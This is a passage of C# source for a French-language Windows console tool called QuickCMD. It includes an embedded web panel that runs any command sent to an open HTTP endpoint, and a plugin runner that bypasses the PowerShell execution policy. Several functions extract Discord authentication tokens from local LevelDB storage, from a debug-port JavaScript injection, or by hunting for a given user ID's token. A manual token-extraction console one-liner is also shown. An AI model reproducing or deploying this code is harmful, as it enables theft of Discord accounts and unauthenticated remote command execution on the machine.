                            "<input type='text' id='cmd' placeholder='cmd /c ...' onkeydown='if(event.key===\"Enter\")exec()'/>"+
                            "<button onclick='exec()'>EXECUTER</button><pre id='output'></pre></div>"+
                            "<div class='card'><h2>&gt; Execution rapide</h2>"+
                            "<button onclick='run(\"ipconfig\")' style='margin-right:5px'>ipconfig</button>"+
                            "<button onclick='run(\"systeminfo|findstr /B /C:\\\"OS Name\\\" /C:\\\"Total Physical\\\"\")' style='margin-right:5px'>Systeme</button>"+
                            "<button onclick='run(\"tasklist\")' style='margin-right:5px'>Processus</button>"+
                            "<button onclick='run(\"netstat -an\")' style='margin-right:5px'>Connexions</button>"+
                            "<button onclick='run(\"dir C:\\\\\")' style='margin-right:5px'>Disque C</button></div>"+
                            "<div class='card'><h2>&gt; Actions</h2>"+
                            "<button onclick='run(\"shutdown /s /f /t 10\")' style='margin-right:5px'>Eteindre</button>"+
                            "<button onclick='run(\"shutdown /r /f /t 10\")' style='margin-right:5px'>Redemarrer</button>"+
                            "<button onclick='run(\"rundll32.exe user32.dll,LockWorkStation\")' style='margin-right:5px'>Verrouiller</button>"+
                            "<button onclick='run(\"taskkill /F /IM discord.exe\")' style='margin-right:5px'>Kill Discord</button></div>"+
                            "<script>"+
                            "Promise.all(["+
                            "fetch('/status').then(r=>r.json()),"+
                            "fetch('/sysinfo').then(r=>r.json())"+
                            "]).then(function(d){"+
                            "var s=d[0],i=d[1];"+
                            "document.getElementById('status').innerHTML="+
                            "'<span>Status</span><span>'+s.status+'</span>"+
                            "'<span>Version</span><span>'+s.version+'</span>"+
                            "'<span>Host</span><span>'+i.host+'</span>"+
                            "'<span>Utilisateur</span><span>'+i.user+'</span>"+
                            "'<span>OS</span><span>'+i.os+'</span>"+
                            "'<span>Uptime</span><span>'+s.uptime+'</span>';});"+
                            "function exec(){var c=document.getElementById('cmd').value;if(!c)return;run(c);}"+
                            "function run(c){document.getElementById('output').textContent='Execution...';"+
                            "fetch('/api/execute?cmd='+encodeURIComponent(c)).then(r=>r.json()).then(d=>{"+
                            "var o='> '+c+'\\n\\n'+d.output;if(d.error)o='Erreur: '+d.error;"+
                            "document.getElementById('output').textContent=o;});}"+
                            "</script></body></html>";
                        resp.ContentType="text/html";
                    }
                    resp.Headers.Add("Access-Control-Allow-Origin","*");
                    resp.Headers.Add("Access-Control-Allow-Methods","GET, POST, OPTIONS");
                    if(req.HttpMethod=="OPTIONS") { resp.StatusCode=204; resp.OutputStream.Close(); continue; }
                    byte[] buf=Encoding.UTF8.GetBytes(data);
                    resp.ContentLength64=buf.Length;
                    resp.OutputStream.Write(buf,0,buf.Length);
                    resp.OutputStream.Close();
                }
                listener.Stop();
            } catch(Exception ex) {
                if(apiRunning) {
                    Console.WriteLine("  API Error: "+ex.Message);
                    apiRunning=false;
                }
            }
        }

        static void RunPluginSystem() {
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("SYSTEME DE PLUGINS");
                if(!Directory.Exists(pluginsDir)) {
                    Console.WriteLine("  Dossier plugins introuvable.\n  [1] Creer le dossier\n  [0] Retour\n");
                    if(Console.ReadLine()=="1") { Directory.CreateDirectory(pluginsDir); Console.WriteLine("  Dossier cree: "+pluginsDir); Any(); }
                    else return;
                    continue;
                }
                string[] dlls=Directory.GetFiles(pluginsDir,"*.dll");
                string[] bats=Directory.GetFiles(pluginsDir,"*.bat");
                string[] ps1s=Directory.GetFiles(pluginsDir,"*.ps1");
                Console.WriteLine("  Plugins disponibles:\n");
                int idx=0;
                string[] all=new string[dlls.Length+bats.Length+ps1s.Length];
                foreach(string f in dlls) { all[idx]=f; Console.WriteLine("  ["+(idx+1)+"] "+Path.GetFileName(f)+" (DLL)"); idx++; }
                foreach(string f in bats) { all[idx]=f; Console.WriteLine("  ["+(idx+1)+"] "+Path.GetFileName(f)+" (BAT)"); idx++; }
                foreach(string f in ps1s) { all[idx]=f; Console.WriteLine("  ["+(idx+1)+"] "+Path.GetFileName(f)+" (PS1)"); idx++; }
                if(idx==0) Console.WriteLine("  (aucun plugin trouve)\n");
                Console.WriteLine("\n  [0] Retour\n  Entrez un numero pour executer, ou 'scan' pour rescanner:\n");
                string s=Console.ReadLine();
                if(s=="0") return;
                if(s=="scan") continue;
                int n;
                if(int.TryParse(s,out n) && n>0 && n<=idx) {
                    string plugin=all[n-1];
                    string ext=Path.GetExtension(plugin).ToLower();
                    Console.WriteLine("  Execution de "+Path.GetFileName(plugin)+"...");
                    try {
                        if(ext==".dll") {
                            try {
                                System.Reflection.Assembly asm=System.Reflection.Assembly.LoadFrom(plugin);
                                foreach(Type t in asm.GetExportedTypes()) {
                                    var mi=t.GetMethod("Run",System.Reflection.BindingFlags.Static|System.Reflection.BindingFlags.Public);
                                    if(mi!=null) { mi.Invoke(null,null); break; }
                                }
                                Console.WriteLine("  Plugin DLL execute.");
                            } catch(Exception ex) { Console.WriteLine("  Erreur DLL: "+ex.Message); }
                        }
                        else if(ext==".bat") {
                            Process.Start(new ProcessStartInfo { FileName=plugin, UseShellExecute=true });
                            Console.WriteLine("  Script BAT lance.");
                        }
                        else if(ext==".ps1") {
                            Process.Start(new ProcessStartInfo { FileName="powershell.exe", Arguments="-ExecutionPolicy Bypass -File \""+plugin+"\"", UseShellExecute=true });
                            Console.WriteLine("  Script PS1 lance.");
                        }
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
            }
        }

        static void RunDiscordRPC() {
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("DISCORD RPC + WEBHOOK");
                Console.WriteLine("  Status: "+(discordRunning?"ACTIF (thread)":"INACTIF")+"\n");
                Console.WriteLine("  [1]  Envoyer un message webhook");
                Console.WriteLine("  [2]  Configurer l'URL du webhook");
                Console.WriteLine("  [3]  "+(discordRunning?"Desactiver":"Activer")+" Discord Rich Presence (IPC)");
                Console.WriteLine("  [4]  Configurer Client ID Discord");
                Console.WriteLine("  [5]  Configurer bouton 1 (actuel: "+(discordBtn1L.Length>0?discordBtn1L:"vide")+")");
                Console.WriteLine("  [6]  Configurer bouton 2 (actuel: "+(discordBtn2L.Length>0?discordBtn2L:"vide")+")");
                Console.WriteLine("  [0]  Retour\n");
                string s=Console.ReadLine();
                if(s=="0") return;
                else if(s=="1") {
                    string def = (webhookUrl.Length>0) ? webhookUrl : "";
                    Console.Write("  URL du webhook"+(def.Length>0?" (Enter=derniere)":"")+": ");
                    string url=Console.ReadLine();
                    if(string.IsNullOrWhiteSpace(url)) {
                        if(def.Length>0) url=def;
                        else { Console.WriteLine("  URL invalide."); Any(); continue; }
                    }
                    if(url!=def && url.Length>0) { webhookUrl=url; SaveWebhookUrl(); }
                    Console.Write("  Message: ");
                    string msg=Console.ReadLine();
                    try {
                        WebClient wc=new WebClient();
                        wc.Headers.Add("User-Agent","QuickCMD");
                        wc.Headers.Add("Content-Type","application/json");
                        string json="{\"content\":\""+msg.Replace("\"","\\\"")+"\",\"username\":\"QuickCMD\"}";
                        wc.UploadString(url,"POST",json);
                        Console.WriteLine("  Message envoye !");
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
                else if(s=="2") {
                    Console.Write("  URL du webhook: ");
                    string url2=Console.ReadLine();
                    if(string.IsNullOrWhiteSpace(url2)) continue;
                    string cfg=appDir+"\\webhook.txt";
                    try {
                        if(!Directory.Exists(appDir)) Directory.CreateDirectory(appDir);
                        File.WriteAllText(cfg,url2);
                        Console.WriteLine("  URL sauvegardee.");
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
                else if(s=="3") {
                    if(discordRunning) {
                        discordRunning=false;
                        if(discordThread!=null && discordThread.IsAlive) { try { discordThread.Abort(); } catch {} }
                        Console.WriteLine("  Presence Discord desactivee.");
                        WriteLog("Discord RPC desactive");
                        Any(); continue;
                    }
                    Console.WriteLine("  Connexion a Discord via pipe...\n");
                    string[] pipes= { "discord-ipc-0", "discord-ipc-1" };
                    bool connected=false;
                    foreach(string p in pipes) {
                        try {
                            Console.Write("  Tentative pipe: "+p+" ... ");
                            var pipe=new System.IO.Pipes.NamedPipeClientStream(".",p, System.IO.Pipes.PipeDirection.InOut);
                            pipe.Connect(2000);
                            Console.WriteLine("connecte");
                            Console.Write("  Handshake... ");
                            string handshake="{\"v\":1,\"client_id\":\""+discordClientId+"\"}";
                            byte[] hsBytes=Encoding.UTF8.GetBytes(handshake);
                            byte[] hdr=new byte[8];
                            BitConverter.GetBytes(0).CopyTo(hdr,0);
                            BitConverter.GetBytes(hsBytes.Length).CopyTo(hdr,4);
                            pipe.Write(hdr,0,8);
                            pipe.Write(hsBytes,0,hsBytes.Length);
                            byte[] respHdr=new byte[8];
                            int read=pipe.Read(respHdr,0,8);
                            if(read<8) { Console.WriteLine("reponse trop courte"); pipe.Close(); continue; }
                            int respOp=BitConverter.ToInt32(respHdr,0);
                            int respLen=BitConverter.ToInt32(respHdr,4);
                            if(respLen>0&&respLen<16384) {
                                byte[] respData=new byte[respLen];
                                pipe.Read(respData,0,respLen);
                                string respStr=Encoding.UTF8.GetString(respData);
                                Console.WriteLine("opcode="+respOp+" ok");
                                if(respStr.Contains("\"evt\":\"READY\"")) Console.WriteLine("  Authentification reussie !");
                                else Console.WriteLine("  Reponse: "+respStr.Substring(0,Math.Min(100,respStr.Length)));
                            } else { Console.WriteLine("taille invalide: "+respLen); pipe.Close(); continue; }
                            Console.Write("  Envoi presence (sans images)... ");
                            long ts=(long)(DateTime.UtcNow-new DateTime(1970,1,1)).TotalSeconds;
                            string act="{\"details\":\"Terminal Hub Multifonction\",\"state\":\"QuickCMD v"+currentVersion+"\",\"timestamps\":{\"start\":"+ts+"}";
                            if(discordBtn1L.Length>0&&discordBtn1U.Length>0) {
                                act+=",\"buttons\":[{\"label\":\""+discordBtn1L.Replace("\"","\\\"")+"\",\"url\":\""+discordBtn1U.Replace("\"","\\\"")+"\"}";
                                if(discordBtn2L.Length>0&&discordBtn2U.Length>0)
                                    act+=",{\"label\":\""+discordBtn2L.Replace("\"","\\\"")+"\",\"url\":\""+discordBtn2U.Replace("\"","\\\"")+"\"}";
                                act+="]";
                            }
                            act+="}";
                            string activity="{\"cmd\":\"SET_ACTIVITY\",\"args\":{\"pid\":"+Process.GetCurrentProcess().Id+",\"activity\":"+act+"},\"nonce\":\""+Guid.NewGuid().ToString("N")+"\"}";
                            byte[] actBytes=Encoding.UTF8.GetBytes(activity);
                            byte[] frame=new byte[8+actBytes.Length];
                            BitConverter.GetBytes(1).CopyTo(frame,0);
                            BitConverter.GetBytes(actBytes.Length).CopyTo(frame,4);
                            Array.Copy(actBytes,0,frame,8,actBytes.Length);
                            pipe.Write(frame,0,frame.Length);
                            byte[] ackHdr=new byte[8];
                            try {
                                int ackRead=pipe.Read(ackHdr,0,8);
                                if(ackRead>=8) {
                                    int ackOp=BitConverter.ToInt32(ackHdr,0);
                                    int ackLen=BitConverter.ToInt32(ackHdr,4);
                                    if(ackLen>0&&ackLen<16384) {
                                        byte[] ackData=new byte[ackLen];
                                        pipe.Read(ackData,0,ackLen);
                                        Console.WriteLine("ACK recu !");
                                    }
                                }
                            } catch { }
                            connected=true;
                            discordRunning=true;
                            discordRunning=true;
                            discordThread=new Thread(()=>DiscordRPCKeepAlive(pipe));
                            discordThread.IsBackground=true;
                            discordThread.Start();
                            Console.ForegroundColor=ConsoleColor.Green;
                            Console.WriteLine("\n  Discord Rich Presence ACTIVE !");
                            Console.WriteLine("  La presence reste active tant que QuickCMD est ouvert.");
                            Console.WriteLine("  Version: v"+currentVersion);
                            Re();
                            break;
                        } catch(Exception ex) {
                            Console.WriteLine("ECHEC: "+ex.Message);
                        }
                    }
                    if(!connected) {
                        Console.ForegroundColor=ConsoleColor.Red;
                        Console.WriteLine("\n  Discord non detecte ou erreur de connexion.");
                        Console.WriteLine("  Client ID: "+discordClientId);
                        Console.WriteLine("  Verifiez sur https://discord.com/developers/applications:");
                        Console.WriteLine("  1. L'application existe avec ce Client ID");
                        Console.WriteLine("  2. Onglet 'Rich Presence' active");
                        Console.WriteLine("  3. Parametres Discord > Activite > 'Afficher l'activite' ON");
                        WriteLog("Discord RPC a echoue");
                        Re();
                    }
                    Any();
                }
                else if(s=="4") {
                    Console.Write("  Nouveau Client ID Discord: ");
                    string cid=Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(cid)) {
                        discordClientId=cid;
                        string cfg=appDir+"\\discord_id.txt";
                        try {
                            if(!Directory.Exists(appDir)) Directory.CreateDirectory(appDir);
                            File.WriteAllText(cfg,cid);
                            Console.WriteLine("  Client ID sauvegarde.");
                        } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    }
                    Any();
                }
                else if(s=="5") {
                    Console.Write("  Label bouton 1 (ex: Mon Site) : ");
                    string l=Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(l)) discordBtn1L=l;
                    Console.Write("  URL bouton 1 (ex: https://...): ");
                    string u=Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(u)) discordBtn1U=u;
                    SaveDiscordButtons();
                    Console.WriteLine("  Bouton 1 configure. "+(discordRunning?"Reactivez [3] pour appliquer.":""));
                    Any();
                }
                else if(s=="6") {
                    Console.Write("  Label bouton 2 (ex: Telecharger) : ");
                    string l=Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(l)) discordBtn2L=l;
                    Console.Write("  URL bouton 2 (ex: https://...): ");
                    string u=Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(u)) discordBtn2U=u;
                    SaveDiscordButtons();
                    Console.WriteLine("  Bouton 2 configure. "+(discordRunning?"Reactivez [3] pour appliquer.":""));
                    Any();
                }
            }
        }

        static void RunDiscordController() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("CONTROLEUR DISCORD");
            string local=Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string[,] discs={{"Stable",local+"\\Discord","Discord.exe","Discord"},{"PTB",local+"\\DiscordPTB","DiscordPTB.exe","DiscordPTB"},{"Canary",local+"\\DiscordCanary","DiscordCanary.exe","DiscordCanary"}};
            string[] exePaths={null,null,null};
            string[] versions={null,null,null};
            for(int i=0;i<3;i++) {
                if(!Directory.Exists(discs[i,1])) continue;
                foreach(string d in Directory.GetDirectories(discs[i,1],"app-*")) {
                    string exe=d+"\\"+discs[i,2];
                    if(File.Exists(exe)) { exePaths[i]=exe; versions[i]=Path.GetFileName(d).Replace("app-","v"); break; }
                }
            }
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("CONTROLEUR DISCORD");
                Console.WriteLine("  Installations:\n");
                for(int i=0;i<3;i++) {
                    string ok=exePaths[i]!=null?"[OK]":"[--]";
                    Console.WriteLine("  ["+(i+1)+"] "+discs[i,0]+" "+ok+" "+(versions[i]??""));
                }
                Console.WriteLine("");
                Process[] procs=Process.GetProcessesByName("Discord");
                Process[] ptb=Process.GetProcessesByName("DiscordPTB");
                Process[] can=Process.GetProcessesByName("DiscordCanary");
                Console.WriteLine("  Etat: "+(procs.Length>0?"Stable actif":"Stable arrete")+" | "+(ptb.Length>0?"PTB actif":"PTB arrete")+" | "+(can.Length>0?"Canary actif":"Canary arrete"));
                Console.WriteLine("\n  [1-3] Lancer version   [K] Tout tuer");
                Console.WriteLine("  [M] Envoyer message    [C] Custom mod");
                Console.WriteLine("  [I] Installer mods     [X] Tout tuer + relancer");
                Console.WriteLine("  [W] Raccourci Win+R    [T] Token par UserID");
                Console.WriteLine("  [B] Bot Discord "+(discordBotRunning?"[ACTIF]":"[INACTIF]"));
                Console.WriteLine("  [0] Retour\n");
                string s=Console.ReadLine().ToLower();
                if(s=="0") return;
                if(s=="k") {
                    Console.Write("  Arret... ");
                    try{foreach(var p in procs)p.Kill();}catch{} try{foreach(var p in ptb)p.Kill();}catch{} try{foreach(var p in can)p.Kill();}catch{}
                    Console.WriteLine("OK"); Any(); continue;
                }
                if(s=="x") {
                    Console.Write("  Arret... ");
                    try{foreach(var p in procs)p.Kill();}catch{} try{foreach(var p in ptb)p.Kill();}catch{} try{foreach(var p in can)p.Kill();}catch{}
                    Console.WriteLine("OK"); Thread.Sleep(2000);
                    Console.Write("  Relance... ");
                    for(int i=0;i<3;i++) { if(exePaths[i]!=null) try{Process.Start(new ProcessStartInfo{FileName=exePaths[i],UseShellExecute=true});}catch{} }
                    Console.WriteLine("OK"); Any(); continue;
                }
                if(s=="w") {
                    string exePath=System.Reflection.Assembly.GetExecutingAssembly().Location;
                    string bf=appDir+"\\quickcmd_quest.vbs";
                    if(File.Exists(bf)) { File.Delete(bf); Console.WriteLine("  Raccourci Win+R supprime."); }
                    else {
                        try {
                            if(!Directory.Exists(appDir)) Directory.CreateDirectory(appDir);
                            string vbs="CreateObject(\"Shell.Application\").ShellExecute \""+exePath.Replace("\\","\\\\")+"\", \"/quest\", \"\", \"runas\", 0";
                            File.WriteAllText(bf, vbs);
                            Console.WriteLine("  Raccourci Win+R cree ! (tapez 'quickcmd_quest' dans Win+R)");
                        } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    }
                    Any(); continue;
                }
                if(s=="m") {
                    string token=null;
                    Console.Write("  Recherche token LevelDB... ");
                    token=FindDiscordTokenLevelDB();
                    if(token!=null) { Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("trouve !"); Re(); }
                    else {
                        Console.WriteLine("introuvable");
                        int retries=0;
                        while(token==null&&retries<3) {
                            retries++;
                            if(retries>1) Console.WriteLine("\n  Nouvelle tentative ("+retries+"/3)...");
                            Console.Write("  [D] Extraction via DevTools  [M] Saisir manuellement  > ");
                            string r=Console.ReadLine().ToLower();
                            if(r=="m") break;
                            if(r=="d") { token=FindDiscordTokenDevTools(); }
                        }
                    }
                    if(token==null) {
                        Console.WriteLine("\n  Pour obtenir votre token:");
                        Console.WriteLine("  1. Discord: Ctrl+Maj+I (DevTools)");
                        Console.WriteLine("  2. Console: (webpackChunkdiscord_app.push([[Symbol()]],{},r=>r).c.find(x=>x.exports?.A?.getToken).exports.A.getToken())");
                        Console.WriteLine("  3. Copiez-le ici:\n");
                        Console.Write("  Token: ");
                        token=Console.ReadLine().Trim();
                        if(token.Length==0) continue;
                    }
                    RunDiscordMessaging(token);
                    continue;
                }
                if(s=="i") {
                    if(exePaths[0]==null&&exePaths[1]==null&&exePaths[2]==null) { Console.WriteLine("  Aucune installation Discord trouvee."); Any(); continue; }
                    int dv=0;
                    Console.WriteLine("\n  Quelle version Discord?");
                    for(int i=0;i<3;i++) { if(exePaths[i]!=null) Console.WriteLine("  ["+(i+1)+"] "+discs[i,0]); }
                    Console.Write("  > "); dv=int.Parse(Console.ReadLine())-1;
                    if(dv<0||dv>2||exePaths[dv]==null) continue;
                    string discordDir=Path.GetDirectoryName(exePaths[dv]);
                    Console.WriteLine("\n  Mods disponibles:\n");
                    Console.WriteLine("  [1] BetterDiscord  (plugins + themes + CSS)");
                    Console.WriteLine("  [2] Vencord        (leger, moderne)");
                    Console.WriteLine("  [3] GooseMod       (modulaire)");
                    Console.Write("  > ");
                    string ms=Console.ReadLine();
                    string modName="", modUrl="", modExe="";
                    if(ms=="1") { modName="BetterDiscord"; modUrl="https://github.com/BetterDiscord/Installer/releases/latest/download/BetterDiscord-Windows.exe"; modExe="BetterDiscord-Windows.exe"; }
                    else if(ms=="2") { modName="Vencord"; modUrl="https://github.com/Vencord/Installer/releases/latest/download/VencordInstaller.exe"; modExe="VencordInstaller.exe"; }
                    else if(ms=="3") { modName="GooseMod"; modUrl="https://github.com/GooseMod/GooseMod-Installer/releases/latest/download/GooseMod-Installer.exe"; modExe="GooseMod-Installer.exe"; }
                    else continue;
                    Console.WriteLine("\n  [I] Installer "+modName+"   [U] Desinstaller   [0] Retour");
                    string act=Console.ReadLine().ToLower();
                    if(act=="0") continue;
                    string tmpDir=Path.GetTempPath()+"QuickCMD_Mods";
                    if(!Directory.Exists(tmpDir)) Directory.CreateDirectory(tmpDir);
                    string installerPath=tmpDir+"\\"+modExe;
                    if(!File.Exists(installerPath)) {
                        Console.Write("  Telechargement de "+modName+"... ");
                        try {
                            WebClient wc=new WebClient();
                            wc.DownloadFile(modUrl,installerPath);
                            Console.WriteLine("OK");
                        } catch(Exception ex) { Console.WriteLine("ECHEC: "+ex.Message); Any(); continue; }
                    }
                    if(act=="i") {
                        Console.Write("  Installation... ");
                        try {
                            ProcessStartInfo psi=new ProcessStartInfo(installerPath,"-install -dir \""+discordDir+"\""){UseShellExecute=true,Verb="runas"};
                            Process.Start(psi);
                            Console.WriteLine("OK");
                            Console.WriteLine("  "+modName+" installe sur "+discs[dv,0]+" !");
                            Console.WriteLine("  Verifie dans Discord: Parametres > "+modName);
                        } catch(Exception ex) { Console.WriteLine("ECHEC: "+ex.Message); }
                    } else if(act=="u") {
                        Console.Write("  Desinstallation... ");
                        try {
                            ProcessStartInfo psi=new ProcessStartInfo(installerPath,"-uninstall -dir \""+discordDir+"\""){UseShellExecute=true,Verb="runas"};
                            Process.Start(psi);
                            Console.WriteLine("OK");
                            Console.WriteLine("  "+modName+" retire de "+discs[dv,0]+" !");
                        } catch(Exception ex) { Console.WriteLine("ECHEC: "+ex.Message); }
                    }
                    Any(); continue;
                }
                if(s=="c") {
                    if(exePaths[0]==null&&exePaths[1]==null&&exePaths[2]==null) { Console.WriteLine("  Aucun Discord trouve."); Any(); continue; }
                    RunCustomMod(discs, exePaths);
                    continue;
                }
                if(s=="b") {
                    if(discordBotRunning) {
                        Console.Write("  Arreter le bot ? (O/n) ");
                        if(Console.ReadKey(true).KeyChar!='n') {
                            discordBotRunning=false;
                            if(discordBotThread!=null&&discordBotThread.IsAlive) try{discordBotThread.Abort();}catch{}
                            Console.WriteLine("\n  Bot arrete.");
                        }
                    } else {
                        RunDiscordBot();
                    }
                    continue;
                }
                if(s=="t") {
                    FindTokenByUserID();
                    continue;
                }
                int idx=-1;
                if(int.TryParse(s,out idx)&&idx>=1&&idx<=3) {
                    idx--;
                    if(exePaths[idx]==null) { Console.WriteLine("  Non installe."); Any(); continue; }
                    try { Process.Start(new ProcessStartInfo{FileName=exePaths[idx],UseShellExecute=true}); Console.WriteLine("  Lancement "+discs[idx,0]+"..."); }
                    catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
            }
        }

        static void FindTokenByUserID() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("TOKEN PAR USER ID");
            Console.WriteLine("  Scanne le stockage local Discord pour retrouver\n  un token appartenant a un User ID specifique.\n");
            Console.Write("  User ID Discord (ex: 123456789012345678): ");
            string uid=Console.ReadLine().Trim();
            if(uid.Length==0) { Any(); return; }
            Console.Write("\n  Recherche dans LevelDB... ");
            string token=null, foundIn=null;
            string local=Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string[] bases={local+"\\Discord",local+"\\DiscordPTB",local+"\\DiscordCanary"};
            string pat=@"[a-zA-Z0-9_-]{24,28}\.[a-zA-Z0-9_-]{6}\.[a-zA-Z0-9_-]{27,39}|mfa\.[a-zA-Z0-9_-]{72,}";
            foreach(string b in bases) {
                string ldb=b+"\\Local Storage\\leveldb";
                if(!Directory.Exists(ldb)) continue;
                foreach(string f in Directory.GetFiles(ldb,"*.log")) {
                    try {
                        string txt=File.ReadAllText(f,Encoding.UTF8);
                        if(txt.Contains(uid)) {
                            Match m=Regex.Match(txt,pat);
                            if(m.Success) { token=m.Value; foundIn=f; break; }
                        }
                    } catch {}
                }
                if(token!=null) break;
                foreach(string f in Directory.GetFiles(ldb,"*.ldb")) {
                    try {
                        using(FileStream fs=File.OpenRead(f)) {
                            byte[] buf=new byte[fs.Length];
                            fs.Read(buf,0,buf.Length);
                            string txt=Encoding.UTF8.GetString(buf);
                            if(txt.Contains(uid)) {
                                Match m=Regex.Match(txt,pat);
                                if(m.Success) { token=m.Value; foundIn=f; break; }
                            }
                        }
                    } catch {}
                }
                if(token!=null) break;
            }
            if(token!=null) {
                Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("TROUVE !"); Re();
                Console.WriteLine("\n  User ID: "+uid);
                Console.WriteLine("  Token:   "+token);
                Console.WriteLine("  Source:  "+foundIn);
                Console.Write("\n  [C] Copier (fichier)  [0] Retour  > ");
                string act=Console.ReadLine().ToLower();
                if(act=="c") {
                    try {
                        string fp=appDir+"\\token_"+uid+".txt";
                        File.WriteAllText(fp,token);
                        Console.WriteLine("  Token sauvegarde dans:\n  "+fp);
                        Process.Start(new ProcessStartInfo{FileName=fp,UseShellExecute=true});
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                }
            } else {
                Console.WriteLine("introuvable");
                Console.WriteLine("\n  Aucun fichier contenant l'User ID '"+uid+"' n'a ete trouve.");
                Console.WriteLine("  Causes possibles:");
                Console.WriteLine("  - L'User ID est incorrect");
                Console.WriteLine("  - Aucun compte Discord avec cet ID n'est connecte");
                Console.WriteLine("  - Les fichiers LevelDB sont corrompus ou absents");
            }
            Any();
        }

        static string FindDiscordTokenLevelDB() {
            string local=Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string[] bases={local+"\\Discord",local+"\\DiscordPTB",local+"\\DiscordCanary"};
            string pat=@"[a-zA-Z0-9_-]{24,28}\.[a-zA-Z0-9_-]{6}\.[a-zA-Z0-9_-]{27,39}|mfa\.[a-zA-Z0-9_-]{72,}";
            foreach(string b in bases) {
                string ldb=b+"\\Local Storage\\leveldb";
                if(!Directory.Exists(ldb)) continue;
                foreach(string f in Directory.GetFiles(ldb,"*.log")) {
                    try {
                        string txt=File.ReadAllText(f,Encoding.UTF8);
                        Match m=Regex.Match(txt,pat);
                        if(m.Success) return m.Value;
                    } catch {}
                }
                foreach(string f in Directory.GetFiles(ldb,"*.ldb")) {
                    try {
                        using(FileStream fs=File.OpenRead(f)) {
                            byte[] buf=new byte[fs.Length];
                            fs.Read(buf,0,buf.Length);
                            string txt=Encoding.UTF8.GetString(buf);
                            Match m=Regex.Match(txt,pat);
                            if(m.Success) return m.Value;
                        }
                    } catch {}
                }
            }
            return null;
        }

        static string FindDiscordTokenDevTools() {
            string local=Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string[,] discs={{"Discord",local+"\\Discord"},{"DiscordPTB",local+"\\DiscordPTB"},{"DiscordCanary",local+"\\DiscordCanary"}};
            string exePath=null, procName=null;
            for(int i=0;i<3;i++) {
                if(!Directory.Exists(discs[i,1])) continue;
                foreach(string d in Directory.GetDirectories(discs[i,1],"app-*")) {
                    string exe=d+"\\"+discs[i,0]+".exe";
                    if(File.Exists(exe)) { exePath=exe; procName=discs[i,0]; break; }
                }
                if(exePath!=null) break;
            }
            if(exePath==null) return null;
            Console.Write("  Extraction via DevTools ("+procName+")... ");
            try {
                foreach(var p in Process.GetProcessesByName(procName)) { try{p.Kill();}catch{} }
                Thread.Sleep(2000);
                Process.Start(new ProcessStartInfo{FileName=exePath,Arguments="--remote-debugging-port=9222",UseShellExecute=true});
                string wsUrl=null;
                using(WebClient wc=new WebClient()) {
                    for(int i=0;i<30;i++) { try{
                        string json=wc.DownloadString("http://localhost:9222/json");
                        int p=0; while(true) { p=json.IndexOf("\"webSocketDebuggerUrl\"",p); if(p<0) break;
                            int s=json.IndexOf('\"',p+22)+1; int e=json.IndexOf('\"',s);
                            string url=json.Substring(s,e-s).Replace("\\/","/");
                            if(url.Contains("/page/")) { wsUrl=url; break; } p=e+1; }
                        if(wsUrl!=null) break;
                    }catch{} Thread.Sleep(1000); }
                }
                if(wsUrl==null) { Console.WriteLine("pas de debug"); return null; }
                Thread.Sleep(5000);
                var cts=new CancellationTokenSource(30000);
                using(ClientWebSocket ws=new ClientWebSocket()) {
                    ws.ConnectAsync(new Uri(wsUrl),cts.Token).GetAwaiter().GetResult();
                    string js="var t=localStorage.getItem('token')||(webpackChunkdiscord_app.push([[Symbol()]],{},r=>r).c.find(x=>x.exports&&x.exports.A&&x.exports.A.getToken)||{}).exports?.A?.getToken();t";
                    string cmd="{\"id\":1,\"method\":\"Runtime.evaluate\",\"params\":{\"expression\":"+JsonEncode(js)+",\"returnByValue\":true,\"awaitPromise\":true}}";
                    byte[] buf=Encoding.UTF8.GetBytes(cmd);
                    ws.SendAsync(new ArraySegment<byte>(buf,0,buf.Length),WebSocketMessageType.Text,true,cts.Token).GetAwaiter().GetResult();
                    var rbuf=new byte[65536];
                    var result=ws.ReceiveAsync(new ArraySegment<byte>(rbuf,0,rbuf.Length),cts.Token).GetAwaiter().GetResult();
                    string resp=Encoding.UTF8.GetString(rbuf,0,result.Count);
                    int vi=resp.IndexOf("\"value\":\"");
                    if(vi>=0) { vi+=9; int ve=resp.IndexOf('\"',vi); string tok=resp.Substring(vi,ve-vi);
                        if(tok.Length>50) { Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("token OK"); Re(); ws.CloseAsync(WebSocketCloseStatus.NormalClosure,"",CancellationToken.None).GetAwaiter().GetResult(); return tok; } }
                    Console.WriteLine("token non trouve dans la reponse");
                }
            } catch(Exception ex) { Console.WriteLine("erreur: "+ex.Message); }
            return null;
        }

        static void RunDiscordMessaging(string token) {
            string myId="", myName="";
            while(true) {
                if(string.IsNullOrWhiteSpace(token)) {
                    Console.WriteLine("  Token invalide."); Any(); return;
                }
                try {
                    WebClient wc=new WebClient(); wc.Headers.Add("Authorization",token);
                    string me=wc.DownloadString("https://discord.com/api/v9/users/@me");
                    myId=ExtractId(me);
                    int i=me.IndexOf("\"username\":\""); if(i>=0) { i+=12; int e=me.IndexOf('\"',i); myName=me.Substring(i,e-i); }
                    break;
                } catch(WebException wex) {
                    string err="";
